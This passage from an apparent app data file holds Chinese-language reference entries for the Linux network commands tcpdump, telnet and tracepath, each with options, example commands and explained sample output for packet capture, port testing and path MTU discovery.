    options: '''- `-i <接口>` / `--interface=<接口>`：指定抓包网卡，例如 `-i eth0`、`-i any`。`any` 是特殊伪接口，表示从所有网卡抓包，但它不进入混杂模式。未指定时 tcpdump 会自动选编号最低的启用接口。

- `-c <数量>`：抓到指定数量的包后自动退出。不写 -c 就会一直抓，直到你按 Ctrl-C 或收到终止信号。做定点采样时很实用，比如只抓 10 个包看看。

- `-w <文件>`：把原始数据包写入文件而不是打印到屏幕，文件通常是 .pcap 格式，可用 -r 读回。文件名给 `-` 时写到标准输出。写文件是缓冲的，想每来一个包就落盘可加 -U。

- `-r <文件>`：从保存的 pcap 文件读取数据包进行分析，而不是实时抓网卡。文件可以是 `-w` 生成的，也可以是 Wireshark 等其他工具生成的，离线读取不需要特殊权限。

- `-n`：禁止把地址解析成名字，即不做 DNS 反查，IP 和端口都以数字显示。这能避免反查带来的延迟和干扰，是抓包最常用的选项之一。

- `-nn`：连端口对应的服务名也不解析（例如显示 53 而不是 domain）。它相当于强化版的 -n，让输出完全是数字，便于脚本处理和精确阅读。

- `-v`：稍微详细一些的输出，对 IP 包会打印 TTL、标识、总长度、选项等，并开启一些完整性检查（如校验和）。写文件时若加 -v，还会每秒向标准错误报告已抓包数量。

- `-vv`：比 -v 更详细，会解码更多协议字段，例如完整展开 NFS 应答、SMB 报文等，输出信息量明显增大。

- `-X`：在解析协议头的同时，以十六进制和 ASCII 两种形式打印每个包的数据部分，但不含链路层头部。分析未知协议或查看载荷内容时很有用。

- `-XX`：与 -X 类似，但十六进制和 ASCII 输出包含链路层头部（如以太网头），能看到更底层的帧结构。

- `-A`：以纯 ASCII 方式打印每个包的数据（不含链路层头部），常用于直接查看网页请求、HTTP 正文等文本内容。当与 -X 或 -XX 同时使用时，-A 不生效。

- `-s <字节数>` / `--snapshot-length=<字节数>`：设置每个包抓取的字节数，默认 262144。设为 0 表示恢复默认值；设得过小会丢掉传输层以上的数据，过大则增加处理开销、可能丢包，被截断的包会显示 `[|proto]`。

- `-e`：在每行输出链路层头部信息，例如以太网的源 MAC、目的 MAC 和协议类型。想看二层地址或 ARP 报文时加上它。

- `-Q <方向>` / `--direction=<方向>`：选择抓包方向，取值 `in`（进入）、`out`（发出）、`inout`（双向）。并非所有平台都支持，具体取决于网卡和驱动。

- `-f`：把外部 IPv4 地址以数字形式显示而不做符号化解析，用来规避某些环境里解析非本地地址时卡住的问题。它依赖抓包接口的 IPv4 地址和掩码来判断"外部"。

- `-C <大小>`：配合 -w 使用，当保存文件超过指定大小就切换到下一个文件。单位默认是百万字节，可用 k、m、g 后缀，例如 `-C 10` 表示约 10MB 一个文件。后续文件名会在原名后加数字 1、2、3……。

- `-W <数量>`：配合 -C 限制保存文件的数量，达到上限后从头覆盖形成轮转缓冲；配合 -G 则限制按时间轮转的文件个数，超限后退出。与 -C、-G 同时使用时行为依版本略有差异。

- `-G <秒数>`：配合 -w 按时间轮转文件，每隔指定秒数生成一个新文件。此时 -w 的文件名应包含 strftime 时间格式（如 `cap-%Y%m%d%H%M%S.pcap`），否则新文件会覆盖旧的。

- `-Z <用户>` / `--relinquish-privileges=<用户>`：以 root 启动后，在打开抓包设备之后把有效用户降为指定用户，降低进程权限，提升安全性。打开输出文件、写文件等操作在此之后进行。

- `-D` / `--list-interfaces`：列出系统中 tcpdump 可以抓包的所有接口，每项带编号和名字。抓包前用它确认接口名非常方便。

- `-l`：让标准输出按行缓冲，便于边抓边通过管道交给其他命令处理，例如 `tcpdump -l | tee capture.txt`。不加重定向到管道时输出可能是块缓冲，看起来"卡住"。

- `-K` / `--dont-verify-checksums`：不校验 IP、TCP、UDP 的校验和。对开启硬件校验和卸载的网卡很有用，否则发出的包可能被错误标记为 bad checksum。

- BPF 过滤表达式放在命令末尾，常用原语包括 `host`（主机）、`src`/`dst`（方向）、`port`（端口）、`tcp`/`udp`/`icmp`（协议），逻辑词 `and`、`or`、`not` 以及括号 `()` 用于组合。由于括号和 `&`、`|` 等是 shell 特殊字符，整个表达式要用单引号包起来，例如 `\u0027tcp and port 80\u0027`。''',
    examples: '''**列出可以抓包的接口**

抓包前先用 -D 确认接口名字。

```bash
tcpdump -D
```

输出（因机器而异）：

```
1.eth0 [Up, Running]
2.lo [Up, Running, Loopback]
3.any (Pseudo-device that captures on all interfaces) [Up, Running]
```

每行前面的编号也可传给 -i，例如 `-i 1` 等价于 `-i eth0`。

**在指定接口上抓包**

用 -i 选中目标网卡开始实时抓包。

```bash
sudo tcpdump -i eth0
```

输出是流经 eth0 的数据包逐行列表，按 Ctrl-C 停止。不加 -i 时 tcpdump 会自己挑一个接口，但不保证是你想要的那个。

**抓取指定数量的包后退出**

用 -c 限制数量，得到一段稳定的样本后自动停。这组三行展示了一个完整的 TCP 三次握手过程，是理解抓包输出的最佳入口。

```bash
sudo tcpdump -c 3 -i eth0
```

输出：

```
10:30:00.123456 IP 192.168.1.10.54321 > 93.184.216.34.80: Flags [S], seq 1234567890, win 64240, options [mss 1460,sackOK,TS val 1234567890 ecr 0,nop,wscale 7], length 0
10:30:00.234567 IP 93.184.216.34.80 > 192.168.1.10.54321: Flags [S.], seq 987654321, ack 1234567891, win 65535, options [mss 1460,sackOK,TS val 1111111111 ecr 1234567890,nop,wscale 7], length 0
10:30:00.234678 IP 192.168.1.10.54321 > 93.184.216.34.80: Flags [.], ack 1, win 502, length 0
```

逐字段解释（以第一行为例）：`10:30:00.123456` 是内核给包打的时间戳，格式为"时:分:秒.微秒"；`IP` 表示这是 IPv4 包；`192.168.1.10.54321` 是源 IP 和源端口，写法是"IP.端口"；`>` 指示传输方向；`93.184.216.34.80` 是目的 IP 和目的端口。

`Flags [S]` 是 TCP 标志位组合，`S` 代表 SYN，说明这是建立连接的第一个包；`seq 1234567890` 是序列号；`win 64240` 是接收窗口大小（字节）；`options [...]` 列出 TCP 选项：`mss 1460` 是最大报文段长度，`sackOK` 表示支持选择性确认，`TS val ... ecr ...` 是时间戳选项，`nop` 是填充，`wscale 7` 是窗口扩大因子；`length 0` 表示载荷长度为 0，即没带数据。

后两行同理：第二行 `Flags [S.]` 是 SYN 加 ACK（点号代表 ACK），是服务端对 SYN 的回应，带 `ack 1234567891` 表示期望收到的下一个序列号；第三行 `Flags [.]` 只有 ACK，是客户端确认收到服务端的 SYN，三次握手完成。常见标志写成 `[P.]`（PSH+ACK，携带数据）、`[F.]`（FIN+ACK，正常关闭）、`[R]`（RST，连接被重置）。

**把抓包结果保存为文件**

用 -w 留证，便于事后用 Wireshark 或 tcpdump -r 分析。

```bash
sudo tcpdump -i eth0 -w capture.pcap -c 100
```

屏幕上几乎不输出解析内容（包都写进文件了），只显示抓包数量提示。生成的文件可用 -r 再读。

**离线读取保存的抓包文件**

用 -r 读 pcap 文件，不需要 root 权限。

```bash
tcpdump -r capture.pcap -n
```

输出与实时抓包格式相同，逐行显示此前保存的每个包。可以叠加过滤表达式只看关心的内容，例如 `tcpdump -r capture.pcap \u0027tcp port 80\u0027`。

**禁止地址解析以加快输出**

用 -n 避免 DNS 反查，IP 直接以数字显示。

```bash
sudo tcpdump -i eth0 -n
```

输出里 `93.184.216.34.80` 这类写法保持数字，而不会尝试解析成域名。抓包时几乎总该加 -n，否则反查会拖慢速度甚至卡住。

**完全用数字显示端口**

-nn 连端口服务名也禁止解析。

```bash
sudo tcpdump -i eth0 -nn
```

输出中端口显示为 `80`、`443`，而不是 `http`、`https`。写日志或做自动化分析时 -nn 更干净。

**查看详细的协议字段**

-v 显示更多头部信息，便于深入排查。

```bash
sudo tcpdump -i eth0 -nn -v -c 1
```

输出一行会显著变长，例如：

```
10:30:05.100000 IP (tos 0x0, ttl 64, id 54321, offset 0, flags [DF], proto TCP (6), length 60)
    192.168.1.10.54322 > 93.184.216.34.80: Flags [S], cksum 0xabcd (correct), seq 1000, win 64240, options [mss 1460,sackOK,TS val 2000 ecr 0,nop,wscale 7], length 0
```

相比默认输出，多了 tos、ttl、id、分片 flags、proto、IP 总长度和校验和等信息。

**以十六进制和 ASCII 查看载荷**

-X 能同时看到包的字节内容和可打印字符。

```bash
sudo tcpdump -i eth0 -nn -X -c 1 \u0027tcp port 80\u0027
```

输出在协议行之后附上进制转储：

```
0x0000:  4500 0034 1234 4000 4006 0000 c0a8 010a  E..4.@.@.......
0x0010:  5db8 d822 d471 0050 0000 0001 0000 0000  ..."..P.........
0x0020:  5002 faf0 0000 0000 0204 05b4 0103 0307  P...............
```

左侧是偏移量和十六进制字节，右侧是对应的 ASCII 字符（不可打印的显示为点）。

**查看包含链路层头部的转储**

-XX 比 -X 多出以太网帧头部分。

```bash
sudo tcpdump -i eth0 -nn -XX -c 1 \u0027icmp\u0027
```

输出开头会多出一段以太网头部字节，如目的 MAC、源 MAC 和以太网类型 `0800`（IPv4）。

**以纯 ASCII 查看载荷**

-A 适合直接读出 HTTP 请求内容，文本一目了然。

```bash
sudo tcpdump -i eth0 -nn -A -s 0 \u0027tcp port 80 and tcp[((tcp[12:1] & 0xf0) >> 2):4] = 0x474554\u0027
```

这段复杂过滤只匹配以 GET 开头的数据包，输出中能看到：

```
E.....@[w.....@...@.......
.....................@..P.@............................
GET /index.html HTTP/1.1
Host: example.com
User-Agent: curl/7.81.0
```

明文请求的行直接可读，这也是手册里说 -A 便于抓网页的原因。

**设置抓包长度**

用 -s 限制每包抓取字节数，0 表示恢复默认。

```bash
sudo tcpdump -i eth0 -nn -s 96 -c 5
```

每包只抓前 96 字节，足以看头部但不含完整载荷；若设得更小，协议解析会出现 `[|tcp]` 之类的截断提示。

**查看链路层地址**

-e 在每行前面加上 MAC 层信息。

```bash
sudo tcpdump -i eth0 -nn -e -c 2 \u0027arp\u0027
```

输出类似：

```
10:31:00.100000 00:11:22:33:44:55 > ff:ff:ff:ff:ff:ff, ethertype ARP (0x0806), length 42
    Request who-has 192.168.1.1 tell 192.168.1.10, length 28
```

可以看到源 MAC、目的广播地址和以太类型。

**按收/发方向抓包**

-Q 只抓进来的或出去的包。

```bash
sudo tcpdump -i eth0 -Q in -nn -c 5
```

这里只显示进入 eth0 的包；若网卡和驱动支持，也可用 `out` 或 `inout`。

**按大小轮转保存文件**

-C 配合 -w 在文件超过阈值时自动新建文件。

```bash
sudo tcpdump -i eth0 -w cap -C 2 -W 3
```

生成 cap、cap1、cap2 三个文件，每个约 2MB，写满三个后从头覆盖，形成固定容量的循环记录。

**按时间轮转保存文件**

-G 配合带时间格式的 -w 每隔一段时间生成一个文件。

```bash
sudo tcpdump -i eth0 -G 600 -w \u0027cap-%Y%m%d%H%M%S.pcap\u0027
```

每 600 秒（10 分钟）生成一个带时间戳的新文件，便于按时间段归档。

**降权运行降低风险**

-Z 在打开抓包设备后把 root 权限降为指定用户。

```bash
sudo tcpdump -i eth0 -Z nobody -nn -c 10
```

抓包设备需要 root 打开，但之后进程以 nobody 身份运行，减小后续处理数据时的安全风险。

**让输出及时通过管道传递**

-l 开启行缓冲，配合管道实时处理。

```bash
sudo tcpdump -i eth0 -nn -l | grep \u0027HTTP\u0027
```

加了 -l 后每抓到一行就交给 grep，能实时筛选出含 HTTP 的记录，否则输出会被缓冲而显得滞后。

**关闭校验和校验**

-K 避免硬件卸载导致的误报。

```bash
sudo tcpdump -i eth0 -nn -K -c 5
```

在开启校验和卸载的网卡上，发出包的校验和可能看起来是错的，加 -K 后不再显示 bad checksum 误导判断。

**按主机过滤**

`host` 原语只抓与指定主机通信的包。

```bash
sudo tcpdump -i eth0 -nn \u0027host 192.168.1.10\u0027
```

输出里每个包的源或目的必有一方是 192.168.1.10，进出双向都包含。

**按源或目的主机过滤**

`src`、`dst` 限定方向，只看某一侧。

```bash
sudo tcpdump -i eth0 -nn \u0027src host 192.168.1.10\u0027
sudo tcpdump -i eth0 -nn \u0027dst host 192.168.1.10\u0027
```

第一条只看该主机发出的包，第二条只看发给它的包，便于区分请求和响应。

**按端口过滤**

`port` 同时匹配源和目的端口。

```bash
sudo tcpdump -i eth0 -nn \u0027port 53\u0027
```

凡是源或目的端口为 53 的包都会显示，DNS 查询和应答都能抓到；也可用 `src port` 或 `dst port` 进一步限定。

**按协议过滤**

`tcp`、`udp`、`icmp` 把范围收敛到单一协议。

```bash
sudo tcpdump -i eth0 -nn \u0027tcp\u0027
sudo tcpdump -i eth0 -nn \u0027icmp\u0027
```

第一条只看 TCP 流量，第二条只看 ICMP（如 ping 的请求与应答），排除其他协议的干扰。

**用逻辑词组合条件**

`and`、`or`、`not` 把多个条件组合起来。

```bash
sudo tcpdump -i eth0 -nn \u0027tcp and port 80\u0027
sudo tcpdump -i eth0 -nn \u0027port 80 or port 443\u0027
sudo tcpdump -i eth0 -nn \u0027not icmp\u0027
```

第一条同时满足 TCP 和 80 端口；第二条匹配 80 或 443 任一端口；第三条排除所有 ICMP 包。

**用括号控制逻辑优先级**

括号能明确组合关系，但必须用引号包住以免被 shell 解释。

```bash
sudo tcpdump -i eth0 -nn \u0027(tcp port 80 or tcp port 443) and not host 192.168.1.10\u0027
```

含义是"端口为 80 或 443，且不与 192.168.1.10 通信"的包，括号让 or 先于 and 计算，逻辑清晰。

**按 TCP 标志过滤连接建立与关闭**

利用 `tcp[tcpflags]` 可以只看会话起止包。

```bash
sudo tcpdump -i eth0 -nn \u0027tcp[tcpflags] & (tcp-syn|tcp-fin) != 0\u0027
```

该表达式匹配带 SYN 或 FIN 标志的包，也就是每个 TCP 会话的开始和结束，便于快速统计连接数量。`&`、`|` 是 shell 特殊字符，务必用单引号。

**按网段过滤流量**

CIDR 写法可以匹配一个网段。

```bash
sudo tcpdump -i eth0 -nn \u0027src net 192.168.1.0/24 and dst port 80\u0027
```

只看来自 192.168.1.0/24 网段、发往 80 端口的流量，适合定位某个子网的 HTTP 访问。''',
  ),
  LinuxCommand(
    name: 'telnet',
    category: CategoryId.network,
    function: '基于 Telnet 协议进行远程登录或测试端口连通性',
    basicUsage: '''```bash
telnet [选项] [主机 [端口]]
```

telnet 是一个基于 Telnet 协议的远程登录工具。连上之后，本机的键盘输入会被送到远端，远端的输出会显示在本机终端上，就像坐在那台机器前面操作一样。最经典的用途是登录远程主机的命令行服务，例如 telnet 192.168.1.10 会尝试连接该主机的 23 端口并进入登录流程。它也可以在主机名后面直接跟一个端口号，例如 telnet 192.168.1.10 80，用来和测试某个服务端口是否监听、是否能正常对话。

不过要特别强调，Telnet 协议以明文方式传输所有数据，包括登录时输入的用户名和密码。任何在链路上抓包的人都能看到这些内容，因此它不适合在不可信的网络里做真正的远程管理，生产环境应改用加密的 SSH。如今 telnet 最常见的角色反而是网络排查：因为它能和目标端口建立一条原始的 TCP 连接并让你手工输入内容，所以常被用来确认某个端口是否开放、服务是否响应，以及服务返回的横幅信息是什么。

连上之后有一个必须知道的操作：按 Ctrl+]（即按住 Ctrl 再按右方括号）会进入 telnet 的本地命令模式，屏幕出现 telnet> 提示符，此时输入 quit 可以断开连接并退出，输入 close 只关闭当前连接而回到命令模式，输入 ? 可以查看所有可用命令。这个转义字符默认是 Ctrl+]，可以用 -e 修改，用 -E 彻底关闭。如果连接根本建立不起来，telnet 通常会在 Trying ... 之后打印 Connection refused 或超时提示，这也是判断端口状态的直接依据。''',
    options: '''- `-l 用户`：连接时把指定的用户名作为 USER 环境变量发给远端，用于自动登录。它要求远端支持 TELNET 的 NEW-ENVIRON 选项，并且隐含了 -a 的行为，例如 telnet -l alice 192.168.1.10。

- `-a`：尝试自动登录。它会通过 ENVIRON 选项把当前用户名（取自登录名）发给远端，省去手动输入用户名的步骤；若远端不支持该选项则退化为普通连接，例如 telnet -a 192.168.1.10。

- `-e 字符`：设置转义字符，默认是 Ctrl+]。连接过程中按下它会进入本地 telnet> 命令模式；若省略参数则不使用转义字符，例如 telnet -e \u0027^P\u0027 host 把 Ctrl+P 设为转义键。书写时通常用 ^ 表示 Ctrl，如 ^] 代表 Ctrl+]。

- `-E`：禁用转义字符功能，使任何字符都不会被当作转义键。这样连接期间就无法用 Ctrl+] 回到命令模式，适合把 telnet 输出交给脚本处理，避免误触，例如 telnet -E host 80。

- `-8`：请求使用 8 位数据通道，即在输入输出两个方向上都尝试协商 TELNET 的 BINARY 选项。默认情况下 telnet 不是 8 位干净的，传输二进制数据或某些非 ASCII 内容时需要打开它，例如 telnet -8 host。

- `-K`：明确禁止自动登录远端系统，即使本地配置倾向于自动登录也不发送用户名。当你希望完全手工完成登录过程时使用它。

- `-N`：只使用数字主机地址，不尝试把 IP 反解析成符号主机名。在一些 BSD 与 macOS 版本上提供该选项，用于加快连接、避免 DNS 查询带来的延迟，例如 telnet -N 192.168.1.10。

- `-S 服务类型`：为 telnet 连接设置 IP 服务类型（TOS）字段，参数可以是数值，也可以是系统支持的符号名。用于给连接打上特定的 QoS 标记，例如 telnet -S 0x28 host。

- `-x`：在条件允许时打开数据流加密（依赖 Kerberos 等认证与加密机制）。并非所有系统和远端都支持，若不支持则不起作用；它的存在也提醒我们普通 telnet 默认是不加密的。

- `-4`：强制使用 IPv4 地址解析和连接，例如 telnet -4 host，避免优先走到 IPv6。

- `-6`：强制使用 IPv6 地址解析和连接，例如 telnet -6 host，仅在双方都支持 IPv6 时可用。''',
    examples: '''**测试端口是否连通并查看交互过程**

用 telnet 加主机和端口建立连接，观察前几行输出即可判断端口状态。

```bash
telnet 192.168.1.10 80
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
Escape character is \u0027^]\u0027.
```

逐行说明：Trying 行显示正在尝试连接的地址；Connected 行说明 TCP 连接已经建立，端口是开放的；Escape character is \u0027^]\u0027 提示按 Ctrl+] 可进入本地命令模式。此后光标停留，等待你输入内容发给对端，输入的内容会由 80 端口上的 Web 服务处理。要退出时按 Ctrl+]，在出现的 telnet> 提示符后输入 quit 回车即可。

**端口未开放时的表现**

连接一个没有服务监听的端口，telnet 会明确报错。

```bash
telnet 192.168.1.10 23
```

输出：

```
Trying 192.168.1.10...
telnet: connect to address 192.168.1.10: Connection refused
Unable to connect to remote host: Connection refused
```

Connection refused 表示目标主机可达但拒绝了该连接，通常说明该端口没有服务在监听，或被防火墙主动拒绝；这与超时不同，后者多见于主机不可达或报文被静默丢弃。

**手工发送 HTTP 请求**

连上 Web 服务的 80 端口后，可以直接用键盘敲入 HTTP 请求查看响应头。

```bash
telnet www.example.com 80
```

连接后输入以下内容再回车两次：

```
GET / HTTP/1.0
Host: www.example.com
```

输出（节选）：

```
HTTP/1.0 200 OK
Content-Type: text/html
Content-Length: 1256
Server: ECS (sjc/4E74)

<!doctype html>
<html>...
```

第一行是 HTTP 状态码 200，表示请求成功；随后几行是响应头，说明内容类型、长度和服务器信息；空行之后是网页正文。这种方式能直观看到服务器返回的原始内容，常用于调试 HTTP 服务。

**抓取服务横幅信息**

连上服务端口但不输入任何内容，很多服务会主动吐出版本横幅。

```bash
telnet mail.example.com 25
```

输出：

```
Trying 203.0.113.10...
Connected to mail.example.com.
Escape character is \u0027^]\u0027.
220 mail.example.com ESMTP Postfix
```

220 开头的行是 SMTP 服务器主动发送的问候语，里面常包含软件名称和版本，可用于识别服务类型；按 Ctrl+] 再输入 quit 退出。

**使用指定的用户名自动登录**

用 -l 把用户名发给远端，尝试跳过手工输入用户名的步骤。

```bash
telnet -l alice 192.168.1.10
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
Escape character is \u0027^]\u0027.
Password:
```

远端支持 NEW-ENVIRON 时会自动填入 alice，于是直接提示输入密码；若不支持，仍会要求手工输入用户名。注意密码依然以明文传输。

**尝试自动登录当前用户**

用 -a 发送当前本地用户名。

```bash
telnet -a 192.168.1.10
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
Escape character is \u0027^]\u0027.
Last login: Mon Nov 21 09:12:33 2026 from 192.168.1.5
```

远端接受了自动登录，直接进入系统并显示上次登录信息；这要求远端支持并信任 ENVIRON 选项。

**禁止自动登录**

用 -K 强制手工完成整个登录过程。

```bash
telnet -K 192.168.1.10
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
Escape character is \u0027^]\u0027.
login:
```

即使本地有自动登录配置，这里仍出现 login: 提示等待手工输入用户名。

**修改转义字符**

用 -e 把转义键改成 Ctrl+P，避免与某些应用的快捷键冲突。

```bash
telnet -e \u0027^P\u0027 192.168.1.10
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
Escape character is \u0027^P\u0027.
```

提示里的转义字符变成了 ^P，此后要进入命令模式需按 Ctrl+P 而不是 Ctrl+]。

**禁用转义字符**

用 -E 关闭转义功能，使所有输入都原样发给对端。

```bash
telnet -E 192.168.1.10 80
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
```

注意这里不再出现 Escape character is ... 的提示，因为没有任何字符能触发本地命令模式；要结束连接只能由对端关闭或用其他方式终止进程。

**请求 8 位数据通道**

用 -8 在连接中协商二进制传输。

```bash
telnet -8 192.168.1.10
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
Escape character is \u0027^]\u0027.
```

输出外观和普通连接一样，区别是底层会尝试协商 BINARY 选项，使 8 位字节能够不被转义地传输，适合传输非 ASCII 数据。

**设置服务类型标记**

用 -S 给连接指定 TOS 值，用于配合网络的 QoS 策略。

```bash
telnet -S 0x28 192.168.1.10
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
Escape character is \u0027^]\u0027.
```

输出本身不显示 TOS，需要在网络设备上查看数据包的 DSCP 标记才能确认设置是否生效。

**启用数据流加密（在支持的系统上）**

用 -x 请求加密传输，但依赖 Kerberos 等机制。

```bash
telnet -x 192.168.1.10
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
Escape character is \u0027^]\u0027.
Warning: no encryption negotiated
```

若双方无法协商加密，会给出未加密的警告，此时通信仍是明文，不能当作安全通道使用。

**强制使用 IPv4**

用 -4 确保通过 IPv4 连接。

```bash
telnet -4 www.example.com 80
```

输出：

```
Trying 93.184.216.34...
Connected to www.example.com.
Escape character is \u0027^]\u0027.
```

Trying 行显示的是 IPv4 地址，说明没有解析到 IPv6。

**强制使用 IPv6**

用 -6 只走 IPv6。

```bash
telnet -6 ipv6.google.com 80
```

输出：

```
Trying 2404:6800:4005:80c::200e...
Connected to ipv6.google.com.
Escape character is \u0027^]\u0027.
```

Trying 行显示的是 IPv6 地址；若本机没有 IPv6 连通性，会得到 Network is unreachable 之类的错误。

**不解析主机名**

用 -N 让地址保持数字形式，避免反向 DNS 查询。

```bash
telnet -N 192.168.1.10
```

输出：

```
Trying 192.168.1.10...
Connected to 192.168.1.10.
Escape character is \u0027^]\u0027.
```

Connected 行不会试图显示 hostname，全部以 IP 呈现；该选项常见于 BSD 与 macOS 版本。

**进入本地命令模式查看可用命令**

不带主机参数直接运行 telnet，会先进入 telnet> 命令模式。

```bash
telnet
```

输出：

```
telnet> ?
Commands may be abbreviated.  Commands are:

close     close current connection
display   display operating parameters
open      connect to a site
quit      exit telnet
send      transmit special characters
set       set operating parameters
status    print status information
toggle    toggle operating parameters
z         suspend telnet
?         print help information
telnet>
```

提示符下可以用 open host [port] 发起连接，用 quit 退出；在连接过程中按 Ctrl+] 也会回到这个命令模式。''',
  ),
  LinuxCommand(
    name: 'tracepath',
    category: CategoryId.network,
    function: '探测到目标的路径并自动发现路径 MTU',
    basicUsage: '''```bash
tracepath [选项] 目标主机
```

tracepath 用来追踪一个数据包从本机到目标主机所经过的路由，并顺便测出整条路径的最大传输单元（MTU）。它和 traceroute 很像：把探测包的 TTL 从 1 开始逐跳递增，每一跳的路由器把 TTL 减到 0 后回送 ICMP 超时报文，于是就能逐跳列出路径。最直接的用法是 tracepath www.example.com，它会打印每一跳的地址和往返时间，并在过程中自动尝试不同大小的包来发现路径 MTU。

它最大的特点是无需 root 权限。tracepath 使用普通的 UDP socket，靠接收 ICMP 报文来获取路径信息，不需要构造原始报文，因此普通用户也能直接运行，不像 traceroute 那样常常需要 setuid 或 CAP_NET_RAW。这种设计牺牲了一部分灵活性——它不能像 traceroute 那样切换 ICMP、TCP 等多种探测协议，可调的选项也少得多——但换来的是更高的安全性，不必给程序提升权限，更适合在多用户环境或受限容器里使用。

输出里除了逐跳的时间，还会出现 pmtu 字样，表示探测到的路径 MTU。网络设备的 MTU 往往默认为 1500 字节，如果路径中某一段更小，大包就会在那里被丢弃或被分片，tracepath 能帮你把这个问题暴露出来。每一行末尾的时间是该跳的往返耗时，单位毫秒；若某跳显示 no reply，说明这次探测没有收到回应，可能是设备不回复或对其做了限速，并不一定代表链路故障。最后一行 Resume 汇总了发现的 MTU、去程和回程的跳数。''',
    options: '''- `-n`：只显示数字 IP 地址，不做反向 DNS 解析。DNS 不可用或解析很慢时加上它，输出更快也更干净，例如 tracepath -n 8.8.8.8。

- `-m 跳数`：设置探测的最大跳数，也就是 TTL 上限，默认是 30。目标很远或想看更长的路径时调大，例如 tracepath -m 64 host；结构简单时调小可以更快结束。

- `-p 端口`：指定探测使用的目标 UDP 起始端口。探测包会从该端口开始发送，换端口有时能绕过基于特定端口的过滤，例如 tracepath -p 40000 host。

- `-b`：同时打印 IP 地址和主机名。默认输出通常在两者之间择一显示，加上 -b 后每一跳会同时给出名字和数值地址，方便对照，例如 tracepath -b 8.8.8.8。

- `-l 长度`：设置探测报文的初始长度，单位是字节。通过从一个较大的包开始探测，可以更快地逼近路径 MTU；若怀疑链路 MTU 偏小，可用它指定合适的起始值，例如 tracepath -l 1472 host。''',
    examples: '''**追踪路径并查看路径 MTU**

最典型的用法是直接打印逐跳结果和自动探测到的 MTU。

```bash
tracepath www.example.com
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            1.234ms 
 1:  192.168.1.1                                            1.123ms 
 2:  10.0.0.1                                               8.234ms 
 2:  10.0.0.1                                               8.012ms 
 3:  no reply
 4:  93.184.216.34                                        12.345ms reached
     Resume: pmtu 1500 hops 4 back 4
```

逐行说明：第一行里的 `1?: [LOCALHOST] pmtu 1500` 表示从本机（LOCALHOST）出发，问号是第 1 跳的标记，pmtu 1500 说明当前探测到的路径 MTU 是 1500 字节。随后每行开头是跳数序号，中间是该跳的地址，末尾是往返时间（毫秒）；同一跳可能出现两行，因为程序用不同大小的包各探测一次。第 3 行的 no reply 表示这一跳没有回应，可能是不回复 ICMP 或做了限速。带 reached 的行表示包已到达目标。最后 Resume 一行汇总：pmtu 1500 是最终确认的路径 MTU，hops 4 是去程跳数，back 4 是回程跳数。

**不解析主机名**

用 -n 只显示数字地址，避免反向 DNS 的开销。

```bash
tracepath -n 8.8.8.8
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            1.123ms 
 2:  10.0.0.1                                               7.882ms 
 3:  72.14.214.66                                         11.234ms 
 4:  8.8.8.8                                              12.345ms reached
     Resume: pmtu 1500 hops 4 back 4
```

输出中不再出现主机名，全部以 IP 显示，适合脚本解析。

**限制最大跳数**

用 -m 10 把探测范围限制在 10 跳以内。

```bash
tracepath -m 10 www.example.com
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            1.123ms 
 2:  10.0.0.1                                               8.234ms 
 3:  93.184.216.34                                        12.345ms reached
     Resume: pmtu 1500 hops 3 back 3
```

目标只隔了 3 跳就到达，远小于设定的上限 10。

**指定探测端口**

用 -p 40000 更改探测包使用的目标端口。

```bash
tracepath -p 40000 8.8.8.8
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            1.234ms 
 2:  10.0.0.1                                               8.012ms 
 3:  8.8.8.8                                              12.123ms reached
     Resume: pmtu 1500 hops 3 back 3
```

端口改变不会影响输出格式，但能避开针对默认端口的过滤规则。

**同时显示主机名和 IP**

用 -b 让每一跳同时给出名字和数值地址。

```bash
tracepath -b 8.8.8.8
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  router.local (192.168.1.1)                             1.234ms 
 2:  10.0.0.1 (10.0.0.1)                                    8.012ms 
 3:  dns.google (8.8.8.8)                                  12.345ms reached
     Resume: pmtu 1500 hops 3 back 3
```

每一行在地址后面用括号补上 IP，便于把名字和实际地址对应起来。

**指定初始包长度**

用 -l 1472 从一个较大的包开始探测 MTU。

```bash
tracepath -l 1472 www.example.com
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            1.234ms 
 1:  192.168.1.1                                            1.123ms 
 2:  10.0.0.1                                               8.234ms 
 3:  93.184.216.34                                        12.345ms reached
     Resume: pmtu 1500 hops 3 back 3
```

从 1472 字节的载荷开始探测，能更快逼近链路的实际 MTU；若某段 MTU 更小，就会在对应的 pmtu 行上体现出来。

**探测 IPv6 目标**

tracepath 同样支持 IPv6 地址。

```bash
tracepath ipv6.google.com
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  2404:6800:4005:80c::200e                               8.234ms 
 2:  2404:6800:4005:80c::200e                               8.012ms reached
     Resume: pmtu 1500 hops 2 back 2
```

IPv6 地址直接显示在跳数后面，pmtu 的含义和 IPv4 相同。

**发现较小的路径 MTU**

当路径中存在 MTU 较小的链路时，pmtu 会如实反映。

```bash
tracepath 10.1.1.1
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            1.234ms 
 1:  192.168.1.1                                            1.123ms pmtu 1400
 2:  10.1.1.1                                               8.234ms reached
     Resume: pmtu 1400 hops 2 back 2
```

注意第 1 跳后面的 pmtu 从 1500 降到了 1400，说明路径中某处链路的 MTU 只有 1400 字节，最终 Resume 也确认了这一结果；这对排查大包无法通过的故障非常关键。

**遇到不回应的跳**

某些路由器不回复探测报文，会显示 no reply。

```bash
tracepath 8.8.8.8
```

输出：

```
 1?: [LOCALHOST]                      pmtu 1500
 1:  192.168.1.1                                            1.234ms 
